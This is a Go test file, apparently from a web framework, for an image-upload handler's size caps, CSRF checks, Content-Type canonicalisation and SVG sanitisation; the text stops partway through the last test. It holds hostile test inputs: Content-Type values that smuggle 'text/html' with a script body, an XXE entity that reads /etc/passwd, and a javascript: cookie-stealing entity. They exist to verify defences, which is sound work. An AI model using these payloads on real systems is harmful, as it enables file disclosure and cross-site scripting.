package uploads_test

import (
	"bytes"
	"context"
	"crypto/sha256"
	"encoding/hex"
	"encoding/json"
	"errors"
	"io"
	"mime/multipart"
	"net/http"
	"net/http/httptest"
	"strings"
	"sync"
	"testing"

	"github.com/inxpired/hexago-runtime/htmx"
	"github.com/inxpired/hexago-runtime/middleware"
	"github.com/inxpired/hexago-runtime/uploads"
)

// composition tests through the middleware chain the generator
// really emits, not a hand-rolled MaxBodyBytesMiddleware-only stack. The two
// chains (the open htmx mux and the gated admin mux) are copied from the
// generator. Both wrap the mux in LocaleResolver -> MaxBodyBytesMiddleware ->
// CSRFIssueMiddleware -> CSRFMiddleware -> mux; the open chain adds
// HTMLErrorMiddleware outermost (inert here: it only intercepts requests that
// send HX-Request: true).
const (
	csrfCookie  = "htmx-csrf"
	csrfToken   = "tok-5700"
	globalCap   = 1 << 20 // the generated cfg.MaxBodyBytes default
	routeCap    = 4 << 20 // the upload route's own cap
	twoMiB      = 2 << 20
	uploadPath  = "/admin/uploads"
	plainPath   = "/plain"
	uploadField = "image"
)

type chainBuilder func(maxBody func(http.Handler) http.Handler, mux http.Handler) http.Handler

var composedChains = map[string]chainBuilder{
	"open htmx mux (wiring.go:181)": func(maxBody func(http.Handler) http.Handler, mux http.Handler) http.Handler {
		return htmx.HTMLErrorMiddleware("/auth/login")(middleware.LocaleResolver(middleware.LocaleResolverOpts{})(maxBody(htmx.CSRFIssueMiddleware(csrfCookie)(htmx.CSRFMiddleware(csrfCookie)(mux)))))
	},
	"gated admin mux (auth.go:2525)": func(maxBody func(http.Handler) http.Handler, mux http.Handler) http.Handler {
		return middleware.LocaleResolver(middleware.LocaleResolverOpts{})(maxBody(htmx.CSRFIssueMiddleware(csrfCookie)(htmx.CSRFMiddleware(csrfCookie)(mux))))
	},
}

// plainHandler mimics any other POST route: it reads the whole body and maps a
// MaxBytesError to 413.
func plainHandler(w http.ResponseWriter, r *http.Request) {
	if _, err := io.Copy(io.Discard, r.Body); err != nil {
		http.Error(w, "too large", http.StatusRequestEntityTooLarge)
		return
	}
	w.WriteHeader(http.StatusNoContent)
}

// formMultipart builds a multipart body with an optional csrf_token form field
// (written FIRST, as the no-JS form renders it) and an image part of n bytes.
func formMultipart(t *testing.T, formToken string, n int) (string, *bytes.Buffer) {
	t.Helper()
	var buf bytes.Buffer
	mw := multipart.NewWriter(&buf)
	if formToken != "" {
		if err := mw.WriteField(htmx.FormFieldCSRFToken, formToken); err != nil {
			t.Fatal(err)
		}
	}
	part, err := mw.CreatePart(map[string][]string{
		"Content-Disposition": {`form-data; name="` + uploadField + `"; filename="x.png"`},
		"Content-Type":        {"image/png"},
	})
	if err != nil {
		t.Fatal(err)
	}
	if _, err := part.Write(bytes.Repeat([]byte("a"), n)); err != nil {
		t.Fatal(err)
	}
	if err := mw.Close(); err != nil {
		t.Fatal(err)
	}
	return mw.FormDataContentType(), &buf
}

// post sends body to target through h with the CSRF cookie set and, when
// headerCSRF, the HX-CSRF-Token header (the JS/EasyMDE path).
func post(h http.Handler, target, contentType string, body io.Reader, headerCSRF bool) *httptest.ResponseRecorder {
	req := httptest.NewRequest(http.MethodPost, target, body)
	req.Header.Set("Content-Type", contentType)
	req.AddCookie(&http.Cookie{Name: csrfCookie, Value: csrfToken})
	if headerCSRF {
		req.Header.Set(htmx.HeaderCSRFToken, csrfToken)
	}
	rec := httptest.NewRecorder()
	h.ServeHTTP(rec, req)
	return rec
}

// handlerMux wires the real uploads handler (MaxBytes = routeCap; it lifts the
// global cap for its own route through htmx.RaiseBodyLimit) next to a plain
// route, the way the editor scaffold registers it on the htmx mux.
func handlerMux(t *testing.T) (*http.ServeMux, *stubStorage) {
	t.Helper()
	storage := &stubStorage{}
	mux := http.NewServeMux()
	uploads.NewHandler(storage, uploads.Opts{MaxBytes: routeCap}).RegisterRoutes(mux, "/admin")
	mux.HandleFunc("POST "+plainPath, plainHandler)
	return mux, storage
}

func TestComposedChain_UploadRouteGetsItsOwnCap(t *testing.T) {
	t.Parallel()
	for name, build := range composedChains {
		t.Run(name, func(t *testing.T) {
			t.Parallel()
			mux, storage := handlerMux(t)
			h := build(htmx.MaxBodyBytesMiddleware(globalCap), mux)

			ct, body := formMultipart(t, "", twoMiB)
			if rec := post(h, uploadPath, ct, body, true); rec.Code != http.StatusOK && rec.Code != http.StatusCreated {
				t.Fatalf("header-CSRF 2 MiB upload (over the 1 MiB global cap, under the route cap): status = %d, want 2xx; body=%s", rec.Code, rec.Body.String())
			}
			if n := len(storage.calls()); n != 1 {
				t.Fatalf("storage calls = %d, want 1", n)
			}

			// Same body, non-upload route: the global cap holds.
			ct, body = formMultipart(t, "", twoMiB)
			if rec := post(h, plainPath, ct, body, true); rec.Code != http.StatusRequestEntityTooLarge {
				t.Fatalf("2 MiB multipart on a non-upload route: status = %d, want 413", rec.Code)
			}
			// Positive control: a small body on the same route passes.
			ct, body = formMultipart(t, "", 100)
			if rec := post(h, plainPath, ct, body, true); rec.Code != http.StatusNoContent {
				t.Fatalf("control: small multipart on the non-upload route: status = %d, want 204", rec.Code)
			}

			// Over the route cap is still cut.
			ct, body = formMultipart(t, "", routeCap+1024)
			if rec := post(h, uploadPath, ct, body, true); rec.Code != http.StatusRequestEntityTooLarge {
				t.Fatalf("upload over the route cap: status = %d, want 413", rec.Code)
			}
		})
	}
}

// The no-JS limitation: with no HX-CSRF-Token header CSRFMiddleware parses the
// body for the csrf_token form field under its OWN fixed 1 MiB cap
// (maxCSRFFormBytes), before the upload handler ever runs, so a >1 MiB
// multipart without the header is refused 413 even though the route cap is
// larger.
func TestComposedChain_NoJSFormFieldCSRFUploadOverOneMiBIs413(t *testing.T) {
	t.Parallel()
	for name, build := range composedChains {
		t.Run(name, func(t *testing.T) {
			t.Parallel()
			mux, storage := handlerMux(t)
			h := build(htmx.MaxBodyBytesMiddleware(globalCap), mux)

			ct, body := formMultipart(t, csrfToken, twoMiB)
			rec := post(h, uploadPath, ct, body, false)
			if rec.Code != http.StatusRequestEntityTooLarge {
				t.Fatalf("no-JS 2 MiB multipart: status = %d, want 413 from CSRFMiddleware's fixed 1 MiB cap", rec.Code)
			}
			if !strings.Contains(rec.Body.String(), "csrf: request body too large") {
				t.Errorf("body = %q, want the CSRF cap's own message (proves it was CSRFMiddleware, not the handler)", rec.Body.String())
			}
			if n := len(storage.calls()); n != 0 {
				t.Errorf("storage called %d times for a refused upload", n)
			}

			// Positive control: a small no-JS form post with the token field reaches the handler.
			ct, body = formMultipart(t, csrfToken, 100)
			if rec := post(h, uploadPath, ct, body, false); rec.Code != http.StatusOK && rec.Code != http.StatusCreated {
				t.Fatalf("control: small no-JS upload: status = %d, want 2xx; body=%s", rec.Code, rec.Body.String())
			}
		})
	}
}

// countingBody counts the bytes actually read from a request body.
type countingBody struct {
	io.Reader
	n int64
}

func (c *countingBody) Read(p []byte) (int, error) {
	n, err := c.Reader.Read(p)
	c.n += int64(n)
	return n, err
}

// With the handler's early refusal out of the picture (a bare route that only
// calls RaiseBodyLimit and reads), a urlencoded body must still be cut at the
// global cap, because RaiseBodyLimit refuses to raise for it.
func TestComposedChain_RaiseBodyLimitRefusesUrlencoded(t *testing.T) {
	t.Parallel()
	for name, build := range composedChains {
		t.Run(name, func(t *testing.T) {
			t.Parallel()
			mux := http.NewServeMux()
			mux.HandleFunc("POST "+uploadPath, func(w http.ResponseWriter, r *http.Request) {
				htmx.RaiseBodyLimit(r, routeCap)
				plainHandler(w, r)
			})
			h := build(htmx.MaxBodyBytesMiddleware(globalCap), mux)
			flood := strings.NewReader("a=" + strings.Repeat("b", twoMiB))
			if rec := post(h, uploadPath, "application/x-www-form-urlencoded", flood, true); rec.Code != http.StatusRequestEntityTooLarge {
				t.Fatalf("urlencoded 2 MiB after RaiseBodyLimit: status = %d, want 413", rec.Code)
			}
			ct, body := formMultipart(t, "", twoMiB)
			if rec := post(h, uploadPath, ct, body, true); rec.Code != http.StatusNoContent {
				t.Fatalf("control: multipart 2 MiB after RaiseBodyLimit: status = %d, want 204", rec.Code)
			}
		})
	}
}

// Finding 1: a urlencoded body to the upload route must not get the
// raised cap. net/http's ParseForm buffers the whole body, so raising for it
// would let up to the route cap per request into memory. The handler refuses a
// non-multipart body (400) without reading it; the counting reader proves how
// many bytes were really consumed, and the control proves it does count.
func TestComposedChain_UrlencodedFloodToUploadRouteKeepsGlobalCap(t *testing.T) {
	t.Parallel()
	for name, build := range composedChains {
		t.Run(name, func(t *testing.T) {
			t.Parallel()
			mux, storage := handlerMux(t)
			h := build(htmx.MaxBodyBytesMiddleware(globalCap), mux)

			flood := &countingBody{Reader: strings.NewReader("a=" + strings.Repeat("b", twoMiB))}
			if rec := post(h, uploadPath, "application/x-www-form-urlencoded", flood, true); rec.Code != http.StatusBadRequest {
				t.Fatalf("2 MiB urlencoded body to the upload route: status = %d, want 400, body=%s", rec.Code, rec.Body.String())
			}
			if flood.n > globalCap+1 {
				t.Fatalf("consumed %d bytes of a urlencoded body, want at most the %d global cap", flood.n, globalCap)
			}
			// Positive control: the same-size multipart upload IS read in full.
			ctm, body := formMultipart(t, "", twoMiB)
			read := &countingBody{Reader: body}
			if rec := post(h, uploadPath, ctm, read, true); rec.Code != http.StatusOK && rec.Code != http.StatusCreated {
				t.Fatalf("control: 2 MiB multipart: status = %d", rec.Code)
			}
			if read.n < twoMiB {
				t.Fatalf("control: counting reader saw %d bytes of a 2 MiB multipart upload", read.n)
			}
			if n := len(storage.calls()); n != 1 {
				t.Errorf("storage calls = %d, want 1 (the control upload only)", n)
			}
		})
	}
}

// The PerPathLimit shape: MaxBodyBytesMiddleware configured with PerPathLimit raises the
// cap itself, with NO handler-side RaiseBodyLimit. The route here is a bare
// handler that only applies its own MaxBytesReader, so a pass proves the
// middleware did the raise.
func TestComposedChain_PerPathLimitRaisesUploadRouteOnly(t *testing.T) {
	t.Parallel()
	for name, build := range composedChains {
		t.Run(name, func(t *testing.T) {
			t.Parallel()
			mux := http.NewServeMux()
			mux.HandleFunc("POST "+uploadPath, func(w http.ResponseWriter, r *http.Request) {
				r.Body = http.MaxBytesReader(w, r.Body, routeCap)
				plainHandler(w, r)
			})
			mux.HandleFunc("POST "+plainPath, plainHandler)
			h := build(htmx.MaxBodyBytesMiddleware(globalCap, htmx.PerPathLimit(uploadPath, routeCap)), mux)

			ct, body := formMultipart(t, "", twoMiB)
			if rec := post(h, uploadPath, ct, body, true); rec.Code != http.StatusNoContent {
				t.Fatalf("2 MiB multipart to the PerPathLimit route: status = %d, want 204", rec.Code)
			}
			ct, body = formMultipart(t, "", twoMiB)
			if rec := post(h, plainPath, ct, body, true); rec.Code != http.StatusRequestEntityTooLarge {
				t.Fatalf("2 MiB multipart to another route: status = %d, want 413", rec.Code)
			}
			flood := strings.NewReader("a=" + strings.Repeat("b", twoMiB))
			if rec := post(h, uploadPath, "application/x-www-form-urlencoded", flood, true); rec.Code != http.StatusRequestEntityTooLarge {
				t.Fatalf("2 MiB urlencoded body to the PerPathLimit route: status = %d, want 413", rec.Code)
			}
			ct, body = formMultipart(t, "", routeCap+1024)
			if rec := post(h, uploadPath, ct, body, true); rec.Code != http.StatusRequestEntityTooLarge {
				t.Fatalf("multipart over the PerPathLimit cap: status = %d, want 413", rec.Code)
			}
		})
	}
}

// The part Content-Type is attacker-controlled and the stored value is what a
// CDN or browser later serves the object as. A value that only starts like an
// allowed type ("image/png;, text/html") must be refused, and an accepted one
// must reach Storage as the bare canonical media type.
func TestHandler_PartContentTypeIsCanonicalised(t *testing.T) {
	const (
		htmlish = "hello <script>alert(1)</script>"
		svg     = `<svg xmlns="http://www.w3.org/2000/svg"><rect width="1" height="1"/></svg>`
	)
	withSVG := uploads.Opts{AllowedContentTypes: []string{"image/png", "image/svg+xml"}}

	tests := []struct {
		name        string
		opts        uploads.Opts
		contentType string
		body        string
		wantType    string // "" means: rejected with 400, nothing stored
		wantExt     string
	}{
		{name: "list after empty parameter", contentType: "image/png;, text/html", body: htmlish},
		{name: "list after parameter", contentType: "image/png;x=1, text/html", body: htmlish},
		{name: "list after charset", contentType: "image/png; charset=binary, text/html", body: htmlish},
		{name: "upper case with spaces", contentType: "IMAGE/PNG ; a=b;,text/html", body: htmlish},
		{name: "bare list", contentType: "image/png, text/html", body: htmlish},
		{name: "parameter without value", contentType: "image/png ;x", body: htmlish},
		{name: "duplicate parameter", contentType: "image/png; a=1; a=2", body: htmlish},
		{name: "svg list after empty parameter", opts: withSVG, contentType: "image/svg+xml;, text/html", body: svg},
		{name: "svg list after parameter", opts: withSVG, contentType: "image/svg+xml;x=1, text/html", body: svg},

		{name: "parameter dropped", contentType: "image/png; charset=binary", body: "PNGDATA", wantType: "image/png", wantExt: ".png"},
		{name: "quoted list in parameter dropped", contentType: `image/png; a="x, text/html"`, body: "PNGDATA", wantType: "image/png", wantExt: ".png"},
		{name: "case folded", contentType: "IMAGE/JPEG", body: "JPEGDATA", wantType: "image/jpeg", wantExt: ".jpg"},
		{name: "trailing semicolon", contentType: "image/gif;", body: "GIFDATA", wantType: "image/gif", wantExt: ".gif"},
		{name: "svg parameter dropped", opts: withSVG, contentType: "image/svg+xml; charset=utf-8", body: svg, wantType: "image/svg+xml", wantExt: ".svg"},
	}
	for _, tc := range tests {
		t.Run(tc.name, func(t *testing.T) {
			storage := &stubStorage{}
			h := uploads.NewHandler(storage, tc.opts)
			ct, body := buildMultipart(t, "image", "x.png", tc.contentType, []byte(tc.body))
			req := httptest.NewRequest(http.MethodPost, "/admin/uploads", body)
			req.Header.Set("Content-Type", ct)
			rec := httptest.NewRecorder()
			h.ServeHTTP(rec, req)

			calls := storage.calls()
			if tc.wantType == "" {
				if rec.Code != http.StatusBadRequest {
					t.Errorf("%q: status = %d, want 400; body=%s", tc.contentType, rec.Code, rec.Body.String())
				}
				if len(calls) != 0 {
					t.Errorf("%q: stored %d object(s) with content type %q, want none", tc.contentType, len(calls), calls[0].contentType)
				}
				return
			}
			if rec.Code != http.StatusOK {
				t.Fatalf("%q: status = %d, want 200; body=%s", tc.contentType, rec.Code, rec.Body.String())
			}
			if len(calls) != 1 {
				t.Fatalf("%q: %d storage calls, want 1", tc.contentType, len(calls))
			}
			if calls[0].contentType != tc.wantType {
				t.Errorf("%q: stored content type = %q, want %q", tc.contentType, calls[0].contentType, tc.wantType)
			}
			if !strings.HasSuffix(calls[0].key, tc.wantExt) {
				t.Errorf("%q: key = %q, want suffix %q", tc.contentType, calls[0].key, tc.wantExt)
			}
		})
	}
}

// an over-cap upload must answer 413 with a fixed "file too large"
// message instead of the generic 400 "could not read upload".
func TestHandler_OverCapUploadAnswers413(t *testing.T) {
	storage := &stubStorage{}
	h := uploads.NewHandler(storage, uploads.Opts{MaxBytes: 1 << 20})

	big := bytes.Repeat([]byte("a"), 2<<20)
	ct, mp := buildMultipart(t, "image", "x.png", "image/png", big)
	req := httptest.NewRequest(http.MethodPost, "/admin/uploads", mp)
	req.Header.Set("Content-Type", ct)
	rec := httptest.NewRecorder()
	h.ServeHTTP(rec, req)

	if rec.Code != http.StatusRequestEntityTooLarge {
		t.Fatalf("status = %d, want 413; body=%s", rec.Code, rec.Body.String())
	}
	if !strings.Contains(rec.Body.String(), "file too large (max 1 MB)") {
		t.Errorf("body = %s, want fixed 'file too large (max 1 MB)'", rec.Body.String())
	}
	if strings.Contains(rec.Body.String(), "http: request body too large") {
		t.Errorf("body leaks raw MaxBytesError text: %s", rec.Body.String())
	}
	if n := len(storage.calls()); n != 0 {
		t.Errorf("storage called %d times for a rejected upload", n)
	}
}

// A within-cap malformed body keeps the generic 400.
func TestHandler_MalformedMultipartStays400(t *testing.T) {
	h := uploads.NewHandler(&stubStorage{}, uploads.Opts{MaxBytes: 1 << 20})
	req := httptest.NewRequest(http.MethodPost, "/admin/uploads", strings.NewReader("not multipart"))
	req.Header.Set("Content-Type", "multipart/form-data; boundary=xyz")
	rec := httptest.NewRecorder()
	h.ServeHTTP(rec, req)
	if rec.Code != http.StatusBadRequest {
		t.Fatalf("status = %d, want 400", rec.Code)
	}
}

// TestExtensionFromContentType_DefaultCase pins the `default:` branch
// (returns "") in extensionFromContentType. When an upload arrives without
// a filename extension and has a content-type that is not on the known list,
// the handler still succeeds but stores the object with no extension.
//
// Drives uploads.go extensionFromContentType line 270-272.
func TestExtensionFromContentType_DefaultCase(t *testing.T) {
	storage := &stubStorage{}
	h := uploads.NewHandler(storage, uploads.Opts{
		AllowedContentTypes: []string{"application/octet-stream"},
	})

	// Upload without a file extension and with an unrecognised content-type.
	ct, body := buildMultipart(t, "image", "noext", "application/octet-stream", []byte("BINDATA"))
	req := httptest.NewRequest(http.MethodPost, "/admin/uploads", body)
	req.Header.Set("Content-Type", ct)
	rec := httptest.NewRecorder()
	h.ServeHTTP(rec, req)

	if rec.Code != http.StatusOK {
		t.Fatalf("status %d body=%s", rec.Code, rec.Body.String())
	}
	calls := storage.calls()
	if len(calls) == 0 {
		t.Fatal("expected one storage call")
	}
	// The key should contain sha256/ but no extension after the hex.
	key := calls[0].key
	if !strings.Contains(key, "sha256/") {
		t.Errorf("key %q missing sha256/ segment", key)
	}
	// No dot in the final component of the key (no extension inferred).
	parts := strings.SplitN(key, "sha256/", 2)
	if len(parts) == 2 && strings.Contains(parts[1], ".") {
		t.Errorf("expected no extension for unknown content-type; key=%q", key)
	}
}

// TestExtensionFromContentType_WithParamUnknown pins: unknown content-type
// with a parameter suffix (e.g. application/octet-stream; charset=binary)
// correctly strips the parameter and still returns no extension.
//
// This complements TestExtensionFromContentType_DefaultCase by exercising the
// parameter-stripping code path inside extensionFromContentType's default arm.
func TestExtensionFromContentType_WithParamUnknown(t *testing.T) {
	storage := &stubStorage{}
	h := uploads.NewHandler(storage, uploads.Opts{
		AllowedContentTypes: []string{"application/pdf"},
	})

	ct, body := buildMultipart(t, "image", "noext", "application/pdf; version=1.4", []byte("PDF%"))
	req := httptest.NewRequest(http.MethodPost, "/admin/uploads", body)
	req.Header.Set("Content-Type", ct)
	rec := httptest.NewRecorder()
	h.ServeHTTP(rec, req)

	if rec.Code != http.StatusOK {
		t.Fatalf("status %d body=%s", rec.Code, rec.Body.String())
	}

	var resp map[string]map[string]string
	if err := json.Unmarshal(rec.Body.Bytes(), &resp); err != nil {
		t.Fatalf("decode response: %v", err)
	}
	if resp["data"]["filePath"] == "" {
		t.Errorf("response missing filePath")
	}
}

// TestHandleUpload_MissingContentType drives the code path where a
// multipart file part carries an empty Content-Type header. The handler
// falls back to "application/octet-stream" internally (handleUpload
// line 192-194), so if octect-stream is not in the allowlist the
// request is rejected with 400. This drives the `if contentType == ""`
// branch in handleUpload.
func TestHandleUpload_MissingContentType(t *testing.T) {
	// Default allowlist is images only; octet-stream is not allowed.
	h := uploads.NewHandler(&stubStorage{}, uploads.Opts{})

	// Build a multipart body with NO Content-Type on the file part.
	ct, body := buildMultipart(t, "image", "noext", "", []byte("BYTES"))
	req := httptest.NewRequest(http.MethodPost, "/admin/uploads", body)
	req.Header.Set("Content-Type", ct)
	rec := httptest.NewRecorder()
	h.ServeHTTP(rec, req)

	// application/octet-stream is not in the image allowlist → 400.
	if rec.Code != http.StatusBadRequest {
		t.Errorf("empty part Content-Type should fall back to octet-stream (rejected); got %d body=%s",
			rec.Code, rec.Body.String())
	}
}

// =============================================================================
// sanitizeSVG re-emits input <!DOCTYPE...[<!ENTITY>]> directive
//   verbatim — inert today only because Go's xml encoder &amp;-escapes entity
//   references, a latent sanitizer fragility.
//
// Mechanism: the token-stream loop in sanitizeSVG matched xml.Directive in the
// same case arm as xml.CharData, xml.Comment, and xml.ProcInst, and called
// enc.EncodeToken(t) on it. An xml.Directive for a DOCTYPE declaration with an
// internal entity subset (e.g. <!DOCTYPE svg [<!ENTITY xxe SYSTEM
// "file:///etc/passwd">]>) was therefore re-emitted verbatim into the output
// SVG. Go's xml encoder currently entity-escapes references (&xxe; →
// &amp;xxe;), making the leak inert for browsers parsing the SVG output — but
// the DOCTYPE with SYSTEM/PUBLIC entity declarations is still stored and could
// be processed by downstream XML parsers (CDN transformation pipelines, image
// processing tools) that expand SYSTEM entities before escaping, producing a
// full XXE read.
//
// Fix: split xml.Directive into its own case arm that drops the token
// unconditionally. Sanitized SVG never requires a DOCTYPE; stripping it
// eliminates the fragility at its root.
// =============================================================================

// TestSanitizeSVG_DoctypeWithEntityStripped asserts that a <!DOCTYPE svg
// [<!ENTITY xxe SYSTEM "file:///etc/passwd">]> declaration is stripped from
// the stored SVG output (reproduce-first vector).
//
// RED-before: stored bytes contain "DOCTYPE" and "ENTITY" and "file:///".
// GREEN-after: stored bytes contain neither "DOCTYPE" nor "ENTITY" nor any
// SYSTEM/PUBLIC URI reference.
func TestSanitizeSVG_DoctypeWithEntityStripped(t *testing.T) {
	// Minimal SVG that carries a DOCTYPE with an internal entity subset
	// referencing a local file — the canonical XXE probe payload.
	svgWithDoctype := []byte(`<?xml version="1.0"?>` +
		`<!DOCTYPE svg [<!ENTITY xxe SYSTEM "file:///etc/passwd">]>` +
		`<svg xmlns="http://www.w3.org/2000/svg"><text>&xxe;</text></svg>`)

	stored, status := uploadSVGBody(t, svgWithDoctype)
	if status != http.StatusOK {
		t.Fatalf("#2905 DOCTYPE strip: want 200; got %d", status)
	}
	if strings.Contains(stored, "DOCTYPE") {
		t.Errorf("#2905: DOCTYPE declaration survived sanitization; stored=%s", stored)
	}
	if strings.Contains(stored, "ENTITY") {
		t.Errorf("#2905: ENTITY declaration survived sanitization; stored=%s", stored)
	}
	if strings.Contains(stored, "file:///") {
		t.Errorf("#2905: SYSTEM URI (file:///) survived sanitization; stored=%s", stored)
	}
}

// TestSanitizeSVG_DoctypePublicEntityStripped asserts that a DOCTYPE with a
// PUBLIC entity declaration is also stripped (PUBLIC variant).
func TestSanitizeSVG_DoctypePublicEntityStripped(t *testing.T) {
	svgWithPublic := []byte(`<?xml version="1.0"?>` +
		`<!DOCTYPE svg PUBLIC "-//W3C//DTD SVG 1.1//EN" "http://www.w3.org/Graphics/SVG/1.1/DTD/svg11.dtd">` +
		`<svg xmlns="http://www.w3.org/2000/svg"><circle r="10"/></svg>`)

	stored, status := uploadSVGBody(t, svgWithPublic)
	if status != http.StatusOK {
		t.Fatalf("#2905 PUBLIC DOCTYPE strip: want 200; got %d", status)
	}
	if strings.Contains(stored, "DOCTYPE") {
		t.Errorf("#2905: PUBLIC DOCTYPE declaration survived sanitization; stored=%s", stored)
	}
	if strings.Contains(stored, "w3.org/Graphics/SVG") {
		t.Errorf("#2905: PUBLIC external DTD URI survived sanitization; stored=%s", stored)
	}
	// The circle element must still be present — DOCTYPE strip is non-destructive.
	if !strings.Contains(stored, "circle") {
		t.Errorf("#2905: <circle> lost after DOCTYPE-only sanitization; stored=%s", stored)
	}
}

// TestSanitizeSVG_DoctypeWithInternalEntityInjection asserts that an SVG
// carrying a DOCTYPE that defines an entity whose value is a javascript: URI
// is sanitized so that neither the DOCTYPE nor the javascript: value appears
// in stored bytes (entity-value injection variant).
func TestSanitizeSVG_DoctypeWithInternalEntityInjection(t *testing.T) {
	// An internal entity definition whose expansion value contains javascript:.
	// If the DOCTYPE were preserved and expanded by a downstream parser the
	// javascript: URI would appear in the rendered document.
	svgWithJSEntity := []byte(`<?xml version="1.0"?>` +
		`<!DOCTYPE svg [<!ENTITY payload "javascript:alert(document.cookie)">]>` +
		`<svg xmlns="http://www.w3.org/2000/svg"><a href="&payload;"><text>click</text></a></svg>`)

	stored, status := uploadSVGBody(t, svgWithJSEntity)
	if status != http.StatusOK {
		t.Fatalf("#2905 entity-value injection: want 200; got %d", status)
	}
	if strings.Contains(stored, "DOCTYPE") {
		t.Errorf("#2905: DOCTYPE survived; stored=%s", stored)
	}
	// The entity reference &payload; is entity-escaped by the Go encoder, but
	// the javascript: string must not appear in the stored bytes at all.
	if strings.Contains(stored, "javascript:") {
		t.Errorf("#2905: javascript: entity-value survived sanitization; stored=%s", stored)
	}
}

// TestSanitizeSVG_NoDoctypeInputUnchangedStructure asserts that an SVG with no
// DOCTYPE is unaffected by the DOCTYPE-strip change — a regression guard for
// the happy path (non-regression).
func TestSanitizeSVG_NoDoctypeInputUnchangedStructure(t *testing.T) {
	cleanSVG := []byte(`<svg xmlns="http://www.w3.org/2000/svg" width="200" height="200">` +
		`<rect x="10" y="10" width="100" height="100" fill="green"/>` +
		`</svg>`)

	st := &stubStorage{}
	h := uploads.NewHandler(st, uploads.Opts{
		AllowedContentTypes: []string{"image/svg+xml"},
	})
	ct, body := buildMultipart(t, "image", "x.svg", "image/svg+xml", cleanSVG)
	req := httptest.NewRequest(http.MethodPost, "/admin/uploads", body)
	req.Header.Set("Content-Type", ct)
	rec := httptest.NewRecorder()
	h.ServeHTTP(rec, req)

	if rec.Code != http.StatusOK {
		t.Fatalf("#2905 non-regression: want 200; got %d body=%s", rec.Code, rec.Body.String())
	}
	calls := st.calls()
	if len(calls) != 1 {
		t.Fatalf("#2905 non-regression: expected 1 storage call; got %d", len(calls))
	}
	stored := string(calls[0].body)
	if !strings.Contains(stored, "rect") {
		t.Errorf("#2905 non-regression: <rect> element lost; stored=%s", stored)
	}
	if strings.Contains(stored, "DOCTYPE") {
		t.Errorf("#2905 non-regression: DOCTYPE appeared in output (was not in input); stored=%s", stored)
	}
}

// stubStorage is the in-memory Storage shim used by every test — it
// captures the (key, contentType, body) triple per Upload so tests
// can assert on what the handler asked the backend to store.
type stubStorage struct {
	mu          sync.Mutex
	uploads     []stubUpload
	returnURL   string
	returnError error
}

type stubUpload struct {
	key         string
	contentType string
	body        []byte
}

func (s *stubStorage) Upload(_ context.Context, key string, r io.Reader, contentType string) (string, error) {
	s.mu.Lock()
	defer s.mu.Unlock()
	if s.returnError != nil {
		return "", s.returnError
	}
	body, _ := io.ReadAll(r)
	s.uploads = append(s.uploads, stubUpload{key: key, contentType: contentType, body: body})
	url := s.returnURL
	if url == "" {
		url = "https://cdn.example.com/" + key
	}
	return url, nil
}

func (s *stubStorage) calls() []stubUpload {
	s.mu.Lock()
	defer s.mu.Unlock()
	out := make([]stubUpload, len(s.uploads))
	copy(out, s.uploads)
	return out
}

// buildMultipart builds a multipart body with one image field. The
// contentType arg is what's set on the file part's Content-Type
// header (matches what a real browser sends).
func buildMultipart(t *testing.T, fieldName, fileName, contentType string, body []byte) (string, *bytes.Buffer) {
	t.Helper()
	var buf bytes.Buffer
	mw := multipart.NewWriter(&buf)
	hdr := make(map[string][]string)
	hdr["Content-Disposition"] = []string{`form-data; name="` + fieldName + `"; filename="` + fileName + `"`}
	if contentType != "" {
		hdr["Content-Type"] = []string{contentType}
	}
	part, err := mw.CreatePart(hdr)
	if err != nil {
		t.Fatal(err)
	}
	if _, err := part.Write(body); err != nil {
		t.Fatal(err)
	}
	if err := mw.Close(); err != nil {
		t.Fatal(err)
	}
	return mw.FormDataContentType(), &buf
}

// TestNewHandler_NilStorageReturnsNil pins: constructing without a
// storage backend returns nil, surfacing the misconfiguration at
// wire time rather than panicking on the first request.
func TestNewHandler_NilStorageReturnsNil(t *testing.T) {
	if h := uploads.NewHandler(nil, uploads.Opts{}); h != nil {
		t.Errorf("NewHandler(nil, ...) should return nil; got %v", h)
	}
}

// TestRegisterRoutes_HappyPath pins the route shape: POST {base}/uploads.
func TestRegisterRoutes_HappyPath(t *testing.T) {
	storage := &stubStorage{}
	h := uploads.NewHandler(storage, uploads.Opts{})
	mux := http.NewServeMux()
	h.RegisterRoutes(mux, "/admin")

	contentType, body := buildMultipart(t, "image", "x.png", "image/png", []byte("PNGDATA"))
	req := httptest.NewRequest(http.MethodPost, "/admin/uploads", body)
	req.Header.Set("Content-Type", contentType)
	rec := httptest.NewRecorder()
	mux.ServeHTTP(rec, req)

	if rec.Code != http.StatusOK {
		t.Fatalf("status: want 200; got %d body=%s", rec.Code, rec.Body.String())
	}
	if got := rec.Header().Get("X-Content-Type-Options"); got != "nosniff" {
		t.Errorf("success: X-Content-Type-Options = %q, want nosniff", got)
	}
	var resp map[string]map[string]string
	if err := json.Unmarshal(rec.Body.Bytes(), &resp); err != nil {
		t.Fatalf("decode response: %v body=%s", err, rec.Body.String())
	}
	data, ok := resp["data"]
	if !ok {
		t.Fatalf("response missing data envelope; body=%s", rec.Body.String())
	}
	if data["filePath"] == "" {
		t.Errorf("response data.filePath empty; body=%s", rec.Body.String())
	}
	if data["link"] == "" {
		t.Errorf("response data.link empty (some EasyMDE versions read .link); body=%s", rec.Body.String())
	}
	if data["filePath"] != data["link"] {
		t.Errorf("filePath and link should match; got filePath=%q link=%q", data["filePath"], data["link"])
	}
}

// TestRegisterRoutes_DefaultBase pins: passing "" for base falls
// back to /admin so the EasyMDE init script's hard-coded
// imageUploadEndpoint /admin/uploads keeps working.
func TestRegisterRoutes_DefaultBase(t *testing.T) {
	h := uploads.NewHandler(&stubStorage{}, uploads.Opts{})
	mux := http.NewServeMux()
	h.RegisterRoutes(mux, "")

	contentType, body := buildMultipart(t, "image", "x.png", "image/png", []byte("PNGDATA"))
	req := httptest.NewRequest(http.MethodPost, "/admin/uploads", body)
	req.Header.Set("Content-Type", contentType)
	rec := httptest.NewRecorder()
	mux.ServeHTTP(rec, req)

	if rec.Code != http.StatusOK {
		t.Errorf("default base /admin should accept POST /admin/uploads; got %d body=%s", rec.Code, rec.Body.String())
	}
}

// TestHandler_ContentAddressedKey pins the key shape: same bytes →
// same SHA-256 hex → same key. Re-uploading the identical image is
// safe: same key is overwritten with identical bytes; the public
// URL stays stable.
func TestHandler_ContentAddressedKey(t *testing.T) {
	storage := &stubStorage{}
	h := uploads.NewHandler(storage, uploads.Opts{})

	body := []byte("imagebytes")
	expectedHash := hex.EncodeToString(sha256Sum(body))

	for i := range 2 {
		ct, mp := buildMultipart(t, "image", "x.png", "image/png", body)
